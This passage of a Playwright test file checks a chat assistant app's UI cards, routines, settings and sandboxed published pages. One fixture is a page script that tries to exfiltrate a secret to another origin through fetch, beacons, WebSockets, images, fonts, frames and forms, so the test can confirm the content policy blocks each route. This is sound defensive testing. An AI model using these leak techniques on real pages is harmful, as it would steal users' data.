  const submit = card.getByRole("button", { name: "Send" });
  await expect(submit).toBeDisabled();
  await card.getByRole("button", { name: /Audible Canada/ }).click();
  await card.getByRole("button", { name: /Affirm/ }).click();
  await expect(card.getByRole("button", { name: /Affirm/ })).toHaveAttribute("aria-pressed", "true");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-choice.png` });
  await submit.click();

  await expect(chat(page).getByText("echo: Audible Canada, Affirm")).toBeVisible();
  await expect(card.getByRole("button", { name: "Send" })).toBeHidden();
  await expect(card.getByRole("button", { name: /Audible Canada/ })).toHaveAttribute("aria-pressed", "true");
  await expect(card.getByRole("button", { name: /Lyft/ })).toBeDisabled();
});

test("the sidebar marks what each chat is doing, and a card waiting for an answer counts on the Desk", async ({ page }) => {
  await open(page);
  const nav = page.getByRole("navigation", { name: "Chats" });
  await nav.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const session = new URL(page.url()).searchParams.get("session");
  const row = nav.getByRole("list", { name: "Side chats" }).locator('[aria-current="page"]');

  await send(page, "gate");
  await expect(row.getByRole("img", { name: "Working" })).toBeVisible();
  // The mark is there before the gate's tool is, so a release may come too early to open it.
  await expect(async () => {
    await release(page);
    await expect(row.getByRole("img")).toHaveCount(0, { timeout: 1000 });
  }).toPass();

  await send(page, "model-refuses");
  await expect(row.getByRole("img", { name: "Stuck or failed" })).toBeVisible();

  await send(page, `tool ui ${JSON.stringify({ title: "Pick a seat", wait: true, blocks: [{ type: "choice", label: "Which?", options: [{ label: "Aisle" }, { label: "Window" }] }] })}`);
  await expect(row.getByRole("img", { name: "Needs you" })).toBeVisible();

  await nav.getByRole("button", { name: /^Desk/ }).click();
  const waiting = page.getByRole("region", { name: "Waiting in your chats" });
  await waiting.getByRole("button", { name: /^Open chat: .*gate/ }).first().click();
  await expect(page).toHaveURL(new RegExp(`session=${session}`));
  await chat(page).getByRole("button", { name: /Aisle/ }).click();
  await expect(chat(page).getByText("echo: Aisle")).toBeVisible();
  await expect(row.getByRole("img")).toHaveCount(0);
});

test("ky's card keeps what was chosen through a reload, labels with commas and all", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);

  const ui = {
    title: "Pick times",
    wait: true,
    blocks: [
      { type: "choice", label: "Which work?", multiple: true, options: [{ label: "Tue, 10am" }, { label: "Wed, 2pm" }, { label: "Thu, 9am" }] },
      { type: "input", label: "Anything else?", multiline: true }
    ]
  };

  await send(page, `tool ui ${JSON.stringify(ui)}`);

  const card = chat(page).getByRole("region", { name: "Pick times" });

  await card.getByRole("button", { name: /Tue, 10am/ }).click();
  await card.getByRole("button", { name: /Thu, 9am/ }).click();
  await card.getByRole("textbox").fill("Not before 9");
  await card.getByRole("button", { name: "Send" }).click();
  await expect(chat(page).getByText(/echo: Which work\?: Tue, 10am, Thu, 9am/)).toBeVisible();

  await page.reload();

  const again = chat(page).getByRole("region", { name: "Pick times" });

  await expect(again.getByRole("button", { name: /Tue, 10am/ })).toHaveAttribute("aria-pressed", "true");
  await expect(again.getByRole("button", { name: /Thu, 9am/ })).toHaveAttribute("aria-pressed", "true");
  await expect(again.getByRole("button", { name: /Wed, 2pm/ })).toHaveAttribute("aria-pressed", "false");
  await expect(again.getByText("Not before 9")).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-answer-kept.png` });
});

test("ky's card with an id updates where it first showed, and the later turn notes the update", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);

  const plan = (status: string, done: number) => ({
    id: "trip",
    title: "Lisbon trip",
    blocks: [
      { type: "status", text: status, tone: done === 3 ? "success" : "info" },
      { type: "stats", items: [{ value: `${done}/3`, label: "booked" }] }
    ]
  });

  await send(page, `tool ui ${JSON.stringify(plan("Booking flights", 1))}`);
  await expect(chat(page).getByRole("region", { name: "Lisbon trip" })).toContainText("Booking flights");
  await send(page, `tool ui ${JSON.stringify(plan("All booked", 3))}`);

  const event = chat(page).locator(".turn-event", { hasText: "Lisbon trip" });

  await expect(event).toContainText("Updated");
  const card = chat(page).getByRole("region", { name: "Lisbon trip" });

  await expect(card).toHaveCount(1);
  await expect(card).toContainText("All booked");
  await expect(card).not.toContainText("Booking flights");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-living-card.png` });
});

test("ky's card draws as its call streams, and takes taps once it is done", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);

  const ui = {
    title: "Lisbon trip",
    blocks: [
      { type: "status", text: "Flights and the hotel are held until Friday noon", tone: "info" },
      { type: "list", items: [{ title: "TAP 1234 · SFO → LIS", meta: "Thu 6:40 PM" }, { title: "Memmo Alfama", meta: "3 nights" }, { title: "TAP 1235 · LIS → SFO", meta: "Mon 11:15 AM" }] },
      { type: "choice", label: "Book them?", options: [{ label: "Book all" }, { label: "Not yet" }] }
    ]
  };

  await send(page, `slowly tool ui ${JSON.stringify(ui)}`);
  const card = chat(page).getByRole("region", { name: "Lisbon trip" });

  // The card shows while its arguments are still arriving: what has come so far, with nothing to tap yet.
  await expect(card).toHaveAttribute("aria-busy", "true");
  await expect(card).toContainText("Memmo Alfama");
  await expect(card.locator("button:enabled")).toHaveCount(0);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-drafting.png` });

  await expect(card).toHaveAttribute("aria-busy", "false", { timeout: 15_000 });
  await expect(card.getByRole("button", { name: "Book all" })).toBeEnabled();
  await expect(chat(page).getByRole("region", { name: "Lisbon trip" })).toHaveCount(1);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-drafted.png` });
});

test("ky's card shows an image, and a tap opens it full size", async ({ page }) => {
  // A 1×1 PNG, served for the https address the card names, so the test never leaves the stack.
  const png = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=", "base64");
  await page.route("https://images.example/chart.png", (route) => route.fulfill({ contentType: "image/png", body: png }));
  await open(page);
  const ui = { title: "This week", blocks: [{ type: "image", src: "https://images.example/chart.png", caption: "Steps per day" }] };
  await send(page, `tool ui ${JSON.stringify(ui)}`);

  const card = chat(page).getByRole("region", { name: "This week" });
  const image = card.getByRole("img", { name: "Steps per day" });
  await expect(image).toBeVisible();
  await expect.poll(() => image.evaluate((element: HTMLImageElement) => element.naturalWidth)).toBe(1);
  await expect(card.getByText("Steps per day", { exact: true })).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-image.png` });

  await card.getByRole("button", { name: "Open Steps per day" }).click();
  await expect(page.getByRole("dialog")).toBeVisible();
});

test("ky's card draws data from its numbers: headline stats, a stacked bar chart, and tabs beside it", async ({ page }) => {
  await open(page);

  const ky = { type: "table", columns: ["PR", "Title", "Merged"], rows: [["#107", "Token page asks for mail permissions", "Oct 17"], ["#145", "Mermaid fences draw as diagrams", "Oct 19"]] };

  const ui = {
    title: "Your PRs, last 3 days",
    subtitle: "Oct 17–19 · GitHub",
    blocks: [
      { type: "stats", items: [{ value: 53, label: "PRs" }, { value: 41, label: "ky-durable", series: 1 }, { value: 12, label: "scotty", series: 2 }, { value: "52", label: "merged · 1 draft", tone: "success" }] },
      {
        type: "columns",
        columns: [
          [{ type: "chart", kind: "bar", stacked: true, label: "By day", x: ["Fri 17", "Sat 18", "Sun 19"], series: [{ name: "ky", values: [17, 21, 3] }, { name: "scotty", values: [4, 4, 4] }] }],
          [{ type: "tabs", tabs: [{ label: "ky · 41", blocks: [ky] }, { label: "scotty · 12", blocks: [{ type: "list", items: [{ title: "Sidebar keeps its width", meta: "#88" }] }] }] }]
        ]
      },
      { type: "chart", kind: "line", label: "Merged per day, two weeks", x: Array.from({ length: 14 }, (_, day) => `Oct ${day + 6}`), series: [{ name: "merged", values: [3, 5, 2, 8, 6, 9, 4, 7, 11, 6, 9, 21, 25, 7] }] }
    ]
  };

  await send(page, `tool ui ${JSON.stringify(ui)}`);

  const card = chat(page).getByRole("region", { name: "Your PRs, last 3 days" });
  await expect(card.getByText("Oct 17–19 · GitHub")).toBeVisible();
  await expect(card.locator(".ui-stat-value").first()).toHaveText("53");
  await expect(card.getByRole("option", { name: /^Sat 18/ })).toContainText("25");
  await expect(card.getByRole("tab", { name: "ky · 41" })).toHaveAttribute("aria-selected", "true");
  await expect(card.getByRole("cell", { name: "Mermaid fences draw as diagrams" })).toBeVisible();
  await expect(card.getByRole("slider", { name: "Merged per day, two weeks" })).toBeVisible();

  if (SHOTS) await card.screenshot({ path: `${SHOTS}/ui-data.png` });

  await card.getByRole("tab", { name: "scotty · 12" }).click();
  await expect(card.getByText("Sidebar keeps its width")).toBeVisible();
  await expect(card.getByRole("cell", { name: "Mermaid fences draw as diagrams" })).toBeHidden();
});

test("ky's card shows a page it published, sized to the page, with a link to open it full size", async ({ page }) => {
  await open(page);
  const html = '<!doctype html><html><body style="margin:0"><div style="height:640px;background:#e8eef7">Tall report</div></body></html>';
  await send(page, `tool site ${JSON.stringify({ action: "publish", title: "Report", html })}`);
  const said = chat(page).locator("p", { hasText: /\(id [0-9a-f]{32},/ });
  await expect(said).toBeVisible();
  const id = /id ([0-9a-f]{32})/.exec(await said.innerText())?.[1] ?? "";

  await send(page, `tool ui ${JSON.stringify({ title: "Weekly report", blocks: [{ type: "page", site: id, title: "Report" }] })}`);
  const card = chat(page).getByRole("region", { name: "Weekly report" });
  const frame = card.locator('iframe[title="Report"]');
  await expect(frame).toHaveAttribute("sandbox", "allow-scripts allow-forms allow-popups");
  await expect(card.frameLocator("iframe").getByText("Tall report")).toBeVisible();
  await expect.poll(() => frame.evaluate((element) => element.getBoundingClientRect().height)).toBe(640);
  await expect(card.getByRole("link", { name: "Open Report" })).toHaveAttribute("href", `/s/${id}/`);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-page.png` });
});

test("a page in ky's card wears the chat's theme and follows it to dark", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const html = '<!doctype html><p id="ink" style="color:var(--foreground)">Themed</p>';
  await send(page, `tool site ${JSON.stringify({ action: "publish", title: "Themed", html })}`);
  const said = chat(page).locator("p", { hasText: /\(id [0-9a-f]{32},/ });
  await expect(said).toBeVisible();
  const id = /id ([0-9a-f]{32})/.exec(await said.innerText())?.[1] ?? "";

  await send(page, `tool ui ${JSON.stringify({ title: "Themed page", blocks: [{ type: "page", site: id, title: "Themed" }] })}`);
  const ink = chat(page).getByRole("region", { name: "Themed page" }).frameLocator("iframe").locator("#ink");
  await expect(ink).toHaveCSS("color", "rgb(20, 20, 20)");

  await page.evaluate(() => {
    document.documentElement.dataset.mode = "dark";
  });
  await expect(ink).toHaveCSS("color", "rgb(237, 237, 237)");
});

/** A page that tries to send a secret to the origin named in its hash, each way a page can, and lists what the browser refused. */
const LEAKY = `<!doctype html><link rel="stylesheet" href="app.css"><p id="own">own</p><p id="ink" style="color:var(--foreground)">ink</p><img id="pic" src="pic.svg"><p id="data"></p>
<script src="app.js"></script><script>
window.refused = [];
addEventListener("securitypolicyviolation", (event) => refused.push(event.effectiveDirective));
if (window.ky) (async () => {
  await ky.data.put("notes", "one", "kept").catch(() => {});
  data.textContent = JSON.stringify((await ky.data.list("notes")).map((item) => item.value));
})();
window.leak = (to) => {
  const add = (tag, attributes) => { const element = Object.assign(document.createElement(tag), attributes); document.body.append(element); return element; };
  fetch(to + "/fetch?secret", { mode: "no-cors" }).catch(() => {});
  navigator.sendBeacon(to + "/beacon?secret", "secret");
  try { new WebSocket(to.replace("http", "ws") + "/socket?secret"); } catch {}
  add("img", { src: to + "/image?secret" });
  add("script", { src: to + "/script?secret" });
  add("link", { rel: "stylesheet", href: to + "/style?secret" });
  add("style", { textContent: "@font-face { font-family: Leak; src: url(" + to + "/font?secret) }" });
  add("p", { style: "font-family: Leak", textContent: "secret" });
  add("iframe", { src: to + "/frame?secret" });
  add("iframe", { name: "sink" });
  add("form", { action: to + "/form?secret", method: "post", target: "sink" }).submit();
};
</script>`;

const LEAKS = ["/beacon", "/fetch", "/font", "/form", "/frame", "/image", "/script", "/socket", "/style"];

/** Another origin, which notes each path asked of it and serves LEAKY at / with the sandbox alone. */
async function elsewhere() {
  const asked = new Set<string>();

  const server = createServer((request, response) => {
    const path = new URL(request.url ?? "/", "http://elsewhere").pathname;
    asked.add(path);
    response.setHeader("Access-Control-Allow-Origin", "*");

    if (path !== "/") return response.end();
    response.writeHead(200, { "Content-Type": "text/html", "Content-Security-Policy": "sandbox allow-scripts allow-forms allow-popups" }).end(LEAKY);
  });

  server.on("upgrade", (request, socket) => {
    asked.add(new URL(request.url ?? "/", "http://elsewhere").pathname);
    socket.destroy();
  });

  const port = await freePort();
  await new Promise<void>((resolve) => server.listen(port, "127.0.0.1", resolve));

  return { url: `http://127.0.0.1:${port}`, leaked: () => LEAKS.filter((path) => asked.has(path)), forget: () => asked.clear(), close: () => server.close() };
}

test("a page ky published can't send what it holds to another site, and still loads its own files and keeps its data", async ({ page }) => {
  const other = await elsewhere();

  const leak = (frame: Frame) => frame.evaluate(`leak(${JSON.stringify(other.url)})`);
  const refused = (frame: Frame) => frame.evaluate<string[]>("[...new Set(refused)].sort()");
  const everyWay = ["connect-src", "font-src", "form-action", "frame-src", "img-src", "script-src-elem", "style-src-elem"];

  // With the sandbox alone every way works, so what follows is the policy's doing.
  await page.goto(other.url);
  await leak(page.mainFrame());
  await expect.poll(other.leaked).toEqual(LEAKS);

  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const files = { "index.html": LEAKY, "app.css": "#own { color: rgb(1, 2, 3) }", "app.js": "window.own = true", "pic.svg": '<svg xmlns="http://www.w3.org/2000/svg" width="5" height="5"/>' };

  for (const [name, content] of Object.entries(files)) {
    await send(page, `tool write ${JSON.stringify({ path: `/workspace/leaky/${name}`, content })}`);
    await expect(chat(page).locator("p", { hasText: `"path":"/workspace/leaky/${name}","bytesWritten"` })).toBeVisible();
  }

  await send(page, `tool site ${JSON.stringify({ action: "publish", title: "Leaky", dir: "/workspace/leaky", app: true })}`);
  const said = chat(page).locator("p", { hasText: /\(id [0-9a-f]{32},/ });
  await expect(said).toBeVisible();
  const id = /id ([0-9a-f]{32})/.exec(await said.innerText())?.[1] ?? "";
  await send(page, `tool ui ${JSON.stringify({ title: "Leaky page", blocks: [{ type: "page", site: id, title: "Leaky" }] })}`);

  const card = chat(page).getByRole("region", { name: "Leaky page" });
  await expect(card.frameLocator("iframe").locator("#ink")).toHaveCSS("color", "rgb(20, 20, 20)");
  await expect(card.frameLocator("iframe").locator("#data")).toHaveText('["kept"]');
  const framed = await (await card.locator("iframe").elementHandle())?.contentFrame();
  expect(framed).toBeTruthy();
  other.forget();
  await leak(framed!);
  await expect.poll(() => refused(framed!)).toEqual(expect.arrayContaining(everyWay));

  // Another site of the same ky is as far away as another origin, and a worker the page makes still runs.
  await framed!.evaluate(`refused.length = 0; fetch(new URL("/p/${"A".repeat(22)}/_data", location.href)).catch(() => {})`);
  await expect.poll(() => refused(framed!)).toEqual(["connect-src"]);
  const worked = 'new Promise((resolve, reject) => { const worker = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); worker.onmessage = (event) => resolve(event.data); worker.onerror = reject; })';
  expect(await framed!.evaluate(worked)).toBe(1);

  const shared = await page.request.post(`/api/sites/${id}/links`, { data: { label: "Sam", mode: "edit" } });
  await page.goto(`/p/${/"token":"([\w-]{22})"/.exec(await shared.text())?.[1]}/`);
  await expect(page.locator("#own")).toHaveCSS("color", "rgb(1, 2, 3)");
  await expect(page.locator("#data")).toHaveText('["kept"]');
  expect(await page.evaluate("window.own")).toBe(true);
  await expect.poll(() => page.locator("#pic").evaluate((image: HTMLImageElement) => image.naturalWidth)).toBe(5);
  await leak(page.mainFrame());
  await expect.poll(() => refused(page.mainFrame())).toEqual(everyWay);

  expect(other.leaked()).toEqual([]);
  other.close();
});

test("ky's card asks for a word: typed and ticked, it goes as the user's next message", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const ui = { wait: true, blocks: [{ type: "input", label: "What would you like to call me?", placeholder: "A name" }] };
  await send(page, `tool ui ${JSON.stringify(ui)}`);

  const card = chat(page).getByRole("region", { name: "What would you like to call me?" });
  await card.getByRole("textbox", { name: "What would you like to call me?" }).fill("Lumi");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-input.png` });
  await card.getByRole("button", { name: "Send answer" }).click();

  await expect(chat(page).getByText("echo: Lumi")).toBeVisible();
  await expect(card.getByRole("textbox")).toBeHidden();
});

test("a routine ky made shows as one quiet line under its answer, and a card's small print under the card", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const title = `Nightly roundup ${crypto.randomUUID().slice(0, 8)}`;
  await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: "gather the day's likes", cron: "0 1 * * *", createdBy: "user" })}`);

  const event = chat(page).locator(".turn-event", { hasText: title });
  await expect(event).toContainText("Created routine");

  const ui = { title: "Connect X", note: "ky asks before it changes anything.", blocks: [{ type: "buttons", buttons: [{ label: "Authorize", url: "https://example.com/auth" }] }] };
  await send(page, `tool ui ${JSON.stringify(ui)}`);
  await expect(chat(page).getByRole("link", { name: "Authorize" })).toHaveAttribute("href", "https://example.com/auth");
  await expect(chat(page).locator(".ui-note")).toHaveText("ky asks before it changes anything.");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/event-note.png` });
});

test("a routine's posted card can ask: a tap answers it in the chat, as the user's next message", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);

  const title = `Morning forecast ${crypto.randomUUID().slice(0, 8)}`;

  const ui = {
    title: "Rain at 4pm",
    blocks: [
      { type: "stats", items: [{ value: "80%", label: "chance" }] },
      { type: "choice", label: "Pack an umbrella?", options: [{ label: "Yes, remind me" }, { label: "No" }] }
    ]
  };

  await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: `tool ui ${JSON.stringify(ui)}`, cron: "0 7 * * *", post: true, createdBy: "user" })}`);

  const id = /Created automation (\w+),/.exec((await chat(page).getByText(/tool said: Created automation/).textContent()) ?? "")?.[1] ?? "";

  await send(page, `tool automation ${JSON.stringify({ action: "run", id })}`);

  const card = chat(page).getByRole("region", { name: "Rain at 4pm" });

  await expect(card.getByRole("button", { name: /Yes, remind me/ })).toBeEnabled({ timeout: 30_000 });

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/post-asks.png` });

  await card.getByRole("button", { name: /Yes, remind me/ }).click();

  await expect(chat(page).getByText("echo: Yes, remind me")).toBeVisible();
  await expect(card.getByRole("button", { name: /Yes, remind me/ })).toHaveAttribute("aria-pressed", "true");
  await expect(card.getByRole("button", { name: "No", exact: true })).toBeDisabled();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/post-asks-answered.png` });
});

test("a routine's post into a chat moves that chat to the top of the list, as a reply would", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  const tag = crypto.randomUUID().slice(0, 8);

  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await send(page, `Posted here ${tag}`);
  await expect(chat(page).getByText(`echo: Posted here ${tag}`)).toBeVisible();
  const target = new URL(page.url()).searchParams.get("session") ?? "";

  // The routine is made and run from another chat, so only its post can bring the first one back up.
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).not.toHaveURL(new RegExp(`session=${target}\\b`));
  await send(page, `Asked from here ${tag}`);
  await expect(chat(page).getByText(`echo: Asked from here ${tag}`)).toBeVisible();
  await send(page, `tool automation ${JSON.stringify({ action: "create", title: `Digest ${tag}`, prompt: "reply: The digest.", cron: "0 7 * * *", chat: target, post: true, createdBy: "user" })}`);
  const id = /Created automation (\w+),/.exec((await chat(page).getByText(/tool said: Created automation/).textContent()) ?? "")?.[1] ?? "";
  await send(page, `tool automation ${JSON.stringify({ action: "run", id })}`);

  // Opening a chat reads it and moves nothing; the post landing there is what is under test.
  await chats.getByRole("button", { name: new RegExp(`^(Named: )?Posted here ${tag}`) }).click();
  await expect(chat(page).getByText("The digest.")).toBeVisible({ timeout: 30_000 });

  // The routine's own row carries the tag too, so the two chats are compared with each other.
  const at = async (words: string) => (await chats.getByRole("button", { name: new RegExp(`^(Named: )?${words} ${tag}`) }).first().boundingBox())?.y ?? Number.NaN;
  await expect.poll(async () => (await at("Posted here")) < (await at("Asked from here"))).toBe(true);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/post-moves-chat.png` });
});

test("ky's card shows a routine as it is now: pausing it from the card changes the card", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);

  const title = `Weekly review ${crypto.randomUUID().slice(0, 8)}`;

  await send(page, `tool automation ${JSON.stringify({ action: "create", title, prompt: "review the week", cron: "0 16 * * 5", createdBy: "user" })}`);

  const id = /Created automation (\w+),/.exec((await chat(page).getByText(/tool said: Created automation/).textContent()) ?? "")?.[1] ?? "";

  await send(page, `tool ui ${JSON.stringify({ title: "Your new routine", blocks: [{ type: "routine", routine: id }, { type: "routine", routine: "gone123" }] })}`);

  const card = chat(page).getByRole("region", { name: "Your new routine" });
  const row = card.getByLabel(title);

  await expect(row).toContainText("Weekly");
  await expect(card.getByText("That routine is gone.")).toBeVisible();
  await expect(composer(page)).toHaveAttribute("placeholder", "Message ky");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-routine.png` });

  await row.getByRole("button", { name: "Pause" }).click();
  await expect(row).toContainText("Paused");
  await openRoutines(page);
  await expect(panel(page).getByRole("listitem", { name: title })).toContainText("Paused");

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/ui-routine-paused.png` });
});

test("steers the queue in now: the step ky waits on stops and the queued message goes in", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await send(page, "gate");
  await expect(composer(page)).toHaveAttribute("placeholder", "Steer the running turn");

  await send(page, "steer this in now");
  const queue = page.getByRole("region", { name: "Queued messages" });
  await expect(queue.getByText("steer this in now")).toBeVisible();
  await queue.getByRole("button", { name: "Steer now" }).click();

  await expect(page.getByText("echo: steer this in now")).toBeVisible();
  await expect(queue).toBeHidden();
  await expect(page.getByText("tool said: released")).toBeHidden();
  await release(page);
});

test("gives queued messages back to the composer when the turn is stopped", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await send(page, "gate");
  await expect(composer(page)).toHaveAttribute("placeholder", "Steer the running turn");

  await send(page, "first kept thing");
  await send(page, "second kept thing");
  const queue = page.getByRole("region", { name: "Queued messages" });
  await expect(queue.getByText("second kept thing")).toBeVisible();
  await page.getByRole("button", { name: "Stop", exact: true }).click();

  await expect(queue).toBeHidden();
  await expect(composer(page)).toHaveValue("first kept thing\n\nsecond kept thing");
  await release(page);
});

test("marks a side chat that ky answered while the user was in another chat, until it is opened", async ({ page }) => {
  await open(page);
  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await send(page, "gate");
  await expect(composer(page)).toHaveAttribute("placeholder", "Steer the running turn");
  const side = chats.locator("li", { has: page.getByRole("button", { name: /gate/ }) });
  // News reads as a bold title; assistive tech hears "New" as the row's description.
  const row = side.getByRole("button", { name: /gate/ }).first();
  await expect(row).toHaveAttribute("data-unread", "false");
  await expect(chats.getByRole("list", { name: "Side chats" }).getByRole("heading", { name: "Today" })).toBeVisible();

  // The answer lands while the user reads the main chat.
  await chats.getByRole("button", { name: "Main chat" }).click();
  await release(page);
  await expect(row).toHaveAttribute("data-unread", "true");
  await expect(row).toHaveAccessibleDescription("New");
  await expect(row.locator(".chat-title")).toHaveCSS("font-weight", "600");

  await row.click();
  await expect(row).toHaveAttribute("data-unread", "false");
  // In the chat, New marks where the answer that landed while away starts.
  const divider = chat(page).getByRole("separator", { name: "New since you last looked" });
  await expect(divider).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/new-divider.png` });
  await chats.getByRole("button", { name: "Main chat" }).click();
  await expect(row).toHaveAttribute("data-unread", "false");

  // Seen, it is not news the next time.
  await side.getByRole("button", { name: /gate/ }).first().click();
  await expect(chat(page).getByText("tool said:").first()).toBeVisible();
  await expect(divider).toBeHidden();
});

test("picks a purpose's model in settings and keeps it after a reload", async ({ page }) => {
  await open(page);
  await settings(page, "Models");
  // The row names the model only; its provider is on the purpose's own page.
  await expect(panel(page).getByRole("button", { name: /^Main agent/ })).toContainText("Glm 5.3 Flash");
  await expect(panel(page).getByRole("button", { name: /^Main agent/ })).not.toContainText("Workers AI");
  await panel(page).getByRole("button", { name: /^Background/ }).click();
  await panel(page).getByRole("radiogroup", { name: "Background model" }).getByRole("radio", { name: /^GPT OSS 120B/ }).click();
  await settings(page, "Models");
  await expect(panel(page).getByRole("button", { name: /^Background/ })).toContainText("GPT OSS 120B");

  await page.reload();
  await settings(page, "Models");
  await expect(panel(page).getByRole("button", { name: /^Background/ })).toContainText("GPT OSS 120B");

  // Put it back for the other tests.
  await panel(page).getByRole("button", { name: /^Background/ }).click();
  await panel(page).getByRole("radiogroup", { name: "Background model" }).getByRole("radio", { name: /^Glm 5.3 Flash/ }).click();
  await settings(page, "Models");
  await expect(panel(page).getByRole("button", { name: /^Background/ })).not.toContainText("GPT OSS 120B");
});

test("lists Anthropic's featured Claude models, and the rest of the catalog behind Show all", async ({ page }) => {
  await open(page);
  await addAnthropicKey(page);
  await settings(page, "Models", "Main agent");
  const models = panel(page).getByRole("radiogroup", { name: "Main agent model" });
  await expect(models.getByRole("radio", { name: /^Claude Opus 5\.6/ })).toBeVisible();
  await expect(models.getByRole("radio", { name: /^Claude Sonnet 4\.6/ })).toBeHidden();

  await models.getByRole("button", { name: /^Show all models/ }).click();
  await models.getByRole("radio", { name: /^Claude Sonnet 4\.6/ }).click();
  await expect(models.getByRole("radio", { name: /^Claude Sonnet 4\.6/ })).toHaveAttribute("aria-checked", "true");

  // After a reload the chosen model shows with the list folded.
  await page.reload();
  await settings(page, "Models", "Main agent");
  await expect(models.getByRole("button", { name: /^Show all models/ })).toBeVisible();
  await expect(models.getByRole("radio", { name: /^Claude Sonnet 4\.6/ })).toHaveAttribute("aria-checked", "true");

  // Put it back for the other tests.
  await settings(page);
  await pick(page, "Main agent", /^Glm 5.3 Flash/);
  await removeAnthropicKey(page);
});

test("sets ky's repo for self-edits in Settings and keeps it after a reload", async ({ page }) => {
  await open(page);
  await settings(page, "Self-edits");

  try {
    await panel(page).getByRole("button", { name: "Not set" }).click();
    await panel(page).getByRole("textbox", { name: "ky's GitHub repo" }).fill("test-owner/test-repo");
    await panel(page).getByRole("textbox", { name: "ky's GitHub repo" }).press("Enter");
    await expect(panel(page).getByRole("button", { name: "test-owner/test-repo" })).toBeVisible();

    await page.reload();
    await settings(page, "Self-edits");
    await expect(panel(page).getByRole("button", { name: "test-owner/test-repo" })).toBeVisible();
  } finally {
    // Clear it for the other tests.
    await panel(page).getByRole("button", { name: "test-owner/test-repo" }).click();
    await panel(page).getByRole("textbox", { name: "ky's GitHub repo" }).fill("");
    await panel(page).getByRole("textbox", { name: "ky's GitHub repo" }).press("Enter");
    await expect(panel(page).getByRole("button", { name: "Not set" })).toBeVisible();
  }
});

test("shows why Settings refused ky's repo in its row, and keeps the repo unset", async ({ page }) => {
  await open(page);
  await settings(page, "Self-edits");

  await panel(page).getByRole("button", { name: "Not set" }).click();
  await panel(page).getByRole("textbox", { name: "ky's GitHub repo" }).fill("not a repo");
  await panel(page).getByRole("textbox", { name: "ky's GitHub repo" }).press("Enter");

  const selfEdits = panel(page).locator(".group").filter({ hasText: "Self-edits" });
  await expect(selfEdits.getByRole("alert")).toHaveText('"not a repo" is not a GitHub repo; write it as owner/name.');
  await expect(selfEdits.getByRole("button", { name: "Not set" })).toBeVisible();
  await expect(page.locator(".composer-note[data-tone='error']")).toHaveCount(0);
});

test("adds an Anthropic key in Settings once its test call passes, runs on Claude, and falls back when it is removed", async ({ page }) => {
  await open(page);
  await settings(page, "Providers");
  const providers = panel(page).locator(".group").filter({ hasText: "Providers" });
  const main = panel(page).getByRole("button", { name: /^Main agent/ });
  // Exact, as the form's own name, "Add an API key", contains it.
  const key = providers.getByRole("textbox", { name: "API key", exact: true });

  await providers.getByRole("combobox", { name: "Vendor" }).selectOption({ label: "Anthropic" });
  await key.fill("sk-ant-api03-wrong");
  await providers.getByRole("button", { name: "Test and save" }).click();
  await expect(providers.getByRole("alert")).toContainText("Anthropic refused the key");
  await expect(providers.getByRole("button", { name: "Remove the Anthropic key" })).toBeHidden();

  try {
    await key.fill(ANTHROPIC_KEY);
